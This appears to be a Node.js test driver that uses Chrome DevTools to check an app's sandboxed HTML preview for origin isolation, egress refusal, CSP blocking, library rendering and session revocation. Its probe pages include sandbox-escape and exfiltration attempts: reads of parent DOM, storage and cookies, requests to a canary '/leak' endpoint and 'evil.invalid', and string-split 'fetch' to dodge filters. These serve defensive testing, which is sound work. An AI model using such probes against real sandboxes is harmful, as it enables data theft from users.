// T59 interactive-preview synthetic Step 0 driver. Node 22 built-ins only.
import { spawn } from "node:child_process";
import { readFileSync, writeFileSync, existsSync, mkdirSync, rmSync } from "node:fs";
import { createHash } from "node:crypto";

const info = JSON.parse(readFileSync(process.argv[2], "utf8"));
const W = process.argv[2].replace(/\/info\.json$/, "/");
const RECORD = W + "record.json";
if (existsSync(RECORD)) throw new Error("refusing to overwrite " + RECORD);
const H = info.app, CANARY = `http://127.0.0.1:${info.canary_port}`, CDP = info.cdp_port;
const CHROME = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome";
const CHROME_UA = '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"';
const sleep = ms => new Promise(r => setTimeout(r, ms));
const lines = [], errors = [];
const line = (name, ok, detail) => lines.push({ line: name, verdict: ok ? "passed" : "failed", detail });
const sha = s => createHash("sha256").update(s).digest("hex");

mkdirSync(W + "chrome-profile");
const chrome = spawn(CHROME, [`--remote-debugging-port=${CDP}`, `--user-data-dir=${W}chrome-profile`,
  "--no-first-run", "--no-default-browser-check", "--window-size=1100,900",
  "--disable-backgrounding-occluded-windows", "about:blank"], { stdio: "ignore" });
let ws, seq = 0; const pending = new Map(), events = [];
const send = (method, params = {}, sessionId) => new Promise((res, rej) => {
  const id = ++seq; pending.set(id, d => d.error ? rej(new Error(method + ": " + JSON.stringify(d.error))) : res(d.result));
  ws.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) }));
});
async function connect() {
  let version;
  for (let i = 0; i < 80 && !version; i++) { await sleep(250); try { version = await (await fetch(`http://127.0.0.1:${CDP}/json/version`)).json(); } catch {} }
  if (!version) throw new Error("Chrome did not answer on CDP");
  ws = new WebSocket(version.webSocketDebuggerUrl);
  await new Promise((res, rej) => { ws.onopen = res; ws.onerror = rej; });
  ws.onmessage = m => { const d = JSON.parse(m.data); if (d.id) { pending.get(d.id)?.(d); pending.delete(d.id); } else events.push(d); };
}
async function open(url) {
  const { targetId } = await send("Target.createTarget", { url });
  const { sessionId } = await send("Target.attachToTarget", { targetId, flatten: true });
  await send("Page.enable", {}, sessionId); await send("Runtime.enable", {}, sessionId);
  await sleep(1800);
  return sessionId;
}
async function evalv(S, expression) {
  const r = await send("Runtime.evaluate", { expression, returnByValue: true, awaitPromise: true }, S);
  if (r.exceptionDetails) throw new Error(r.exceptionDetails.text + " " + (r.exceptionDetails.exception?.description || ""));
  return r.result.value;
}
async function waitFor(fn, ms = 10000) {
  const start = Date.now();
  while (Date.now() - start < ms) { const v = await fn(); if (v) return v; await sleep(150); }
  return null;
}
async function api(path, options = {}) {
  const r = await fetch(H + path, { ...options, headers: { "content-type": "application/json", "sec-ch-ua": CHROME_UA, ...(options.headers || {}) } });
  const data = await r.json().catch(() => null);
  return { status: r.status, data };
}
async function shot(S) { return (await send("Page.captureScreenshot", { format: "png" }, S)).data; }

let file, rev;
async function makeFile() {
  const source = { turn_id: info.turn_id, answer_message_id: info.answer_message_id };
  const made = await api(`/api/conversations/${info.conversation_id}/files`, { method: "POST", body: JSON.stringify({
    name: "interactive-step0.html", join: "newline", sources: [{ ...source, block_index: 0 }, { ...source, block_index: 1 }] }) });
  if (made.status !== 201) throw new Error("file create " + made.status + " " + JSON.stringify(made.data));
  file = made.data; rev = file.revision;
}
async function startCase(S, label, html) {
  const edit = await api(`/api/conversations/${info.conversation_id}/files/${file.id}`, { method: "PUT", body: JSON.stringify({ revision: rev, name: file.name, body: html }) });
  if (edit.status !== 200) throw new Error(label + " edit " + edit.status + " " + JSON.stringify(edit.data));
  rev = edit.data.revision;
  const start = await api("/api/interactive-preview/sessions", { method: "POST", body: JSON.stringify({ kind: "file", conversation_id: info.conversation_id, file_id: file.id, revision: rev }) });
  if (start.status !== 201) return { start };
  const session = start.data;
  await evalv(S, `(()=>{document.querySelectorAll('iframe[data-t59probe]').forEach(x=>x.remove());const f=document.createElement('iframe');f.dataset.t59probe='1';f.sandbox='allow-scripts';f.style.cssText='position:fixed;inset:0;width:100vw;height:100vh;border:0;background:#111';f.src=${JSON.stringify(session.url)};document.body.appendChild(f);return true})()`);
  return { start, session };
}
const msgs = async S => await evalv(S, "window.__msgs||[]");
async function waitMsg(S, pred, ms = 10000) {
  return await waitFor(async () => (await msgs(S)).find(x => x.data && pred(x.data)), ms);
}

try {
  await connect();
  const S = await open(H + "/");
  await evalv(S, `window.__msgs=[];addEventListener('message',e=>{try{window.__msgs.push({origin:e.origin,data:e.data})}catch{}});true`);
  await makeFile();

  // Case 1: opaque origin and app API isolation.
  const beforeCount = (await api("/api/conversations?limit=200")).data.conversations.length;
  const isoHtml = `<!doctype html><script>const out={type:'probe',case:'isolation'};try{window.parent.document.body;out.parent_dom='accessible'}catch(e){out.parent_dom=e.name}try{window.localStorage;out.storage='accessible'}catch(e){out.storage=e.name}try{out.cookie=String(document.cookie)}catch(e){out.cookie=e.name}window['fet'+'ch']('${H}/api/conversations',{method:'POST',headers:{'Content-Type':'application/json'},body:'{}'}).then(()=>out.api='reached').catch(e=>out.api=e.name).finally(()=>parent.postMessage(out,${JSON.stringify(H)}));</script>`;
  const iso = await startCase(S, "isolation", isoHtml);
  const isoMsg = iso.session && await waitMsg(S, d => d.case === "isolation");
  await sleep(800);
  const afterCount = (await api("/api/conversations?limit=200")).data.conversations.length;
  line("opaque origin and API isolation", !!iso.session && !!isoMsg && isoMsg.data.parent_dom === "SecurityError" && isoMsg.data.storage === "SecurityError" && beforeCount === afterCount,
    { started: !!iso.session, message: isoMsg?.data ?? null, beforeCount, afterCount });

  // Case 2: pre-flight egress refusals and runtime CSP canary blocking.
  const egress = `<link rel="preconnect" href="//x"><script>new RTCPeerConnection();new Worker('x');new WebSocket('ws://x');navigator.sendBeacon('https://x');fetch('https://x');import x from "https://evil.invalid/x.js"</script>`;
  const pre = await startCase(S, "egress-refusal", egress);
  line("pre-flight refuses egress constructs", pre.start.status === 200 && pre.start.data?.allowed === false && (pre.start.data.issues || []).length >= 5,
    { status: pre.start.status, issues: pre.start.data?.issues ?? null });
  const dyn = `<!doctype html><script>const out={type:'probe',case:'csp'};window['fet'+'ch']('${CANARY}/leak').then(()=>out.fetch='reached').catch(e=>out.fetch=e.name);new window['Web'+'Socket']('ws://127.0.0.1:${info.canary_port}/ws');setTimeout(()=>parent.postMessage(out,${JSON.stringify(H)}),700)</script>`;
  const csp = await startCase(S, "csp", dyn);
  const cspMsg = csp.session && await waitMsg(S, d => d.case === "csp");
  await fetch(CANARY + "/positive-control").then(r => r.text()).catch(() => "");
  await sleep(500);
  const canaryHits = await (await fetch(CANARY + "/hits")).json();
  const leaked = canaryHits.filter(x => !["/", "/positive-control", "/hits"].includes(x.path));
  line("runtime CSP blocks loopback egress; positive control reaches canary", !!csp.session && !!cspMsg && canaryHits.some(x => x.path === "/positive-control") && leaked.length === 0,
    { message: cspMsg?.data ?? null, canaryHits, leaked });

  // Case 3: offline Three.js renders through both import styles.
  const sceneBody = (label, importMap) => `${importMap}<script type="module">import * as THREE from 'three';import {OrbitControls} from 'three/addons/controls/OrbitControls.js';import {RoomEnvironment} from 'three/addons/environments/RoomEnvironment.js';const renderer=new THREE.WebGLRenderer({antialias:true});renderer.setSize(innerWidth,innerHeight);document.body.style.margin='0';document.body.appendChild(renderer.domElement);const scene=new THREE.Scene();scene.background=new THREE.Color(0x07111f);const camera=new THREE.PerspectiveCamera(60,innerWidth/innerHeight,.1,100);camera.position.set(0,2,5);new OrbitControls(camera,renderer.domElement);const pmrem=new THREE.PMREMGenerator(renderer);scene.environment=pmrem.fromScene(new RoomEnvironment(),0.04).texture;scene.add(new THREE.AmbientLight(0xffffff,.4));const light=new THREE.DirectionalLight(0xffffff,2);light.position.set(2,4,3);scene.add(light);const mesh=new THREE.Mesh(new THREE.BoxGeometry(1.5,1.5,1.5),new THREE.MeshStandardMaterial({color:0x2dd4bf,roughness:.35}));scene.add(mesh);let frames=0;function tick(){mesh.rotation.y+=.04;mesh.rotation.x+=.013;renderer.render(scene,camera);frames++;if(frames===4){const gl=renderer.getContext(),px=new Uint8Array(400);gl.readPixels(Math.floor(innerWidth/2)-5,Math.floor(innerHeight/2)-5,10,10,gl.RGBA,gl.UNSIGNED_BYTE,px);parent.postMessage({type:'probe',case:'${label}',webgl2:gl instanceof WebGL2RenderingContext,frames,pixelSum:px.reduce((a,b)=>a+b,0)},${JSON.stringify(H)})}requestAnimationFrame(tick)}requestAnimationFrame(tick)</script>`;
  const bare = await startCase(S, "three-bare", "<!doctype html><html><head></head><body>" + sceneBody("three-bare", "") + "</body></html>");
  const bareMsg = bare.session && await waitMsg(S, d => d.case === "three-bare", 15000);
  const shot1 = await shot(S); await sleep(500); const shot2 = await shot(S);
  const officialMap = `<script type="importmap">{"imports":{"three":"https://cdn.jsdelivr.net/npm/three@0.180.0/build/three.module.js","three/addons/":"https://cdn.jsdelivr.net/npm/three@0.180.0/examples/jsm/"}}</script>`;
  const cdn = await startCase(S, "three-cdn", "<!doctype html><html><head>" + officialMap + "</head><body>" + sceneBody("three-cdn", "") + "</body></html>");
  const cdnMsg = cdn.session && await waitMsg(S, d => d.case === "three-cdn", 15000);
  const allMsgs = await msgs(S);
  const threeErrors = allMsgs.filter(x => x.data?.type === "t59:error");
  line("offline Three.js r180 WebGL2 renders with bare and official CDN import maps", !!bareMsg && bareMsg.data.webgl2 === true && !!cdnMsg && cdnMsg.data.webgl2 === true && bareMsg.data.frames >= 4 && bareMsg.data.pixelSum > 0 && cdnMsg.data.frames >= 4 && cdnMsg.data.pixelSum > 0 && shot1.length > 10000 && threeErrors.length === 0,
    { bare: bareMsg?.data ?? null, cdn: cdnMsg?.data ?? null, screenshotBytes: shot1.length, capturedScreenshot: true, errors: threeErrors.map(x => x.data) });

  // Case 3b: approved offline Chart.js, Mermaid, KaTeX, and p5.js render in real Chrome.
  const leakCount = hits => hits.filter(x => !["/", "/positive-control", "/hits"].includes(x.path)).length;
  const beforeLibraryHits = await (await fetch(CANARY + "/hits")).json();
  const libsHtml = `<!doctype html><html><head>
<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/katex@0.16.21/dist/katex.min.css">
<script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.7/dist/chart.umd.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/mermaid@11.4.1/dist/mermaid.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/katex@0.16.21/dist/katex.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/p5@1.11.3/lib/p5.min.js"></script>
</head><body><canvas id="chart" width="160" height="100"></canvas><div id="math"></div><div id="diagram"></div><script>
const out={type:'probe',case:'offline-libs'};
const pixels=c=>{try{const x=c.getContext('2d'),d=x.getImageData(0,0,c.width,c.height).data;let n=0;for(let i=0;i<d.length;i++)n+=d[i];return n}catch(e){return -1}};
(async()=>{try{
new Chart(document.getElementById('chart'),{type:'bar',data:{labels:['a','b'],datasets:[{data:[3,5],backgroundColor:'#2dd4bf'}]},options:{animation:false,responsive:false}});
out.chartPixels=pixels(document.getElementById('chart'));
katex.render('E = mc^2',document.getElementById('math'));
out.katex=!!document.querySelector('.katex');
mermaid.initialize({startOnLoad:false,securityLevel:'strict'});
const rendered=await mermaid.render('offline-diagram','graph TD; A-->B;');
document.getElementById('diagram').innerHTML=rendered.svg;
out.mermaidSvg=!!document.querySelector('#diagram svg');
new p5(p=>{p.setup=()=>{p.createCanvas(90,70);p.background(220,30,40)};p.draw=()=>{p.fill(20,80,220);p.rect(10,10,50,30);p.noLoop()}});
setTimeout(()=>{const pc=document.querySelector('.p5Canvas');out.p5Pixels=pc?pixels(pc):-1;out.katexFont=document.fonts.check('16px KaTeX_Main');out.fontStatus=document.fonts.status;out.resources=performance.getEntriesByType('resource').filter(x=>x.name.includes('/vendor/')).map(x=>({name:x.name,type:x.initiatorType}));parent.postMessage(out,${JSON.stringify(H)})},900);
}catch(e){out.exception=String(e&&e.message||e);parent.postMessage(out,${JSON.stringify(H)})}})();
</script></body></html>`;
  const libs = await startCase(S, "offline-libs", libsHtml);
  const libsMsg = libs.session && await waitMsg(S, d => d.case === "offline-libs", 20000);
  await sleep(500);
  const afterLibraryHits = await (await fetch(CANARY + "/hits")).json();
  const allLibMsgs = await msgs(S);
  const libErrors = allLibMsgs.filter(x => x.data?.type === "t59:error");
  const libraryResources = libsMsg?.data?.resources ?? [];
  const expectedLibraryAssets = ["chartjs/chart.umd.min.js", "mermaid/mermaid.min.js", "katex/katex.min.js", "katex/katex.min.css", "p5/p5.min.js"];
  const missingLibraryAssets = expectedLibraryAssets.filter(asset => !libraryResources.some(x => x.name.includes("/vendor/" + asset)));
  line("offline Chart.js Mermaid KaTeX and p5.js render without preview errors, 404s, or canary hits",
    !!libs.session && !!libsMsg && libsMsg.data.chartPixels > 0 && libsMsg.data.mermaidSvg === true && libsMsg.data.katex === true &&
    libsMsg.data.katexFont === true && libsMsg.data.p5Pixels > 0 && libErrors.length === 0 && missingLibraryAssets.length === 0 && leakCount(afterLibraryHits) === leakCount(beforeLibraryHits),
    { message: libsMsg?.data ?? null, errors: libErrors.map(x => x.data), libraryResources, missingLibraryAssets, beforeCanaryLeaks: leakCount(beforeLibraryHits), afterCanaryLeaks: leakCount(afterLibraryHits) });

  // Case 4: exact source line reporting, pause/resume, and server-side stop revocation.
  const throwHtml = "<html>\n<head></head>\n<body>\n<script>\nthrow new Error('T59_LINE_CHECK')\n</script>\n</body></html>";
  const thrown = await startCase(S, "line", throwHtml);
  const errMsg = thrown.session && await waitMsg(S, d => d.type === "t59:error" && String(d.message).includes("T59_LINE_CHECK"));
  line("runtime error maps to original source line", !!errMsg && errMsg.data.location_kind === "source" && errMsg.data.line === 5, errMsg?.data ?? null);
  const tickHtml = `<!doctype html><script>let n=0;function tick(){n++;parent.postMessage({type:'probe',case:'tick',count:n},${JSON.stringify(H)});requestAnimationFrame(tick)}requestAnimationFrame(tick)</script>`;
  const tick = await startCase(S, "tick", tickHtml);
  const firstTick = tick.session && await waitMsg(S, d => d.case === "tick" && d.count > 8);
  await evalv(S, `document.querySelector('iframe[data-t59probe]').contentWindow.postMessage({type:'t59:pause',session:${JSON.stringify(tick.session?.token)},paused:true},'*')`);
  await sleep(350);
  const atPause = (await msgs(S)).filter(x => x.data?.case === "tick").at(-1)?.data.count ?? 0;
  await sleep(550);
  const stillPaused = (await msgs(S)).filter(x => x.data?.case === "tick").at(-1)?.data.count ?? 0;
  await evalv(S, `document.querySelector('iframe[data-t59probe]').contentWindow.postMessage({type:'t59:pause',session:${JSON.stringify(tick.session?.token)},paused:false},'*')`);
  const resumed = await waitFor(async () => ((await msgs(S)).filter(x => x.data?.case === "tick").at(-1)?.data.count ?? 0) > stillPaused + 3, 4000);
  const del = tick.session ? await api(`/api/interactive-preview/sessions/${tick.session.token}`, { method: "DELETE" }) : { status: 0 };
  const gone = tick.session ? await fetch(tick.session.url, { headers: { "Sec-Fetch-Dest": "iframe" } }) : null;
  const vendorGone = tick.session ? await fetch(tick.session.url.replace(/index\.html$/, "vendor/three.module.js")) : null;
  line("pause halts rAF, resume continues it, and Stop revokes index and vendor", !!firstTick && atPause === stillPaused && !!resumed && del.status === 200 && gone?.status === 404 && vendorGone?.status === 404,
    { firstTick: firstTick?.data ?? null, atPause, stillPaused, resumed: !!resumed, deleteStatus: del.status, gone: gone?.status, vendorGone: vendorGone?.status });
} catch (e) {
  errors.push({ case: "driver", error: String(e.stack || e) });
} finally {
  try { chrome.kill("SIGTERM"); } catch {}
  await new Promise((resolve) => { chrome.once("exit", resolve); setTimeout(resolve, 1500); });
  rmSync(W + "chrome-profile", { recursive: true, force: true });
  const record = { date: new Date().toISOString().slice(0, 10), tool: "t59-interactive-step0", synthetic: true, lines, errors };
  writeFileSync(RECORD, JSON.stringify(record, null, 2));
  setTimeout(() => process.exit(errors.length ? 1 : lines.some(x => x.verdict === "failed") ? 1 : 0), 300);
}
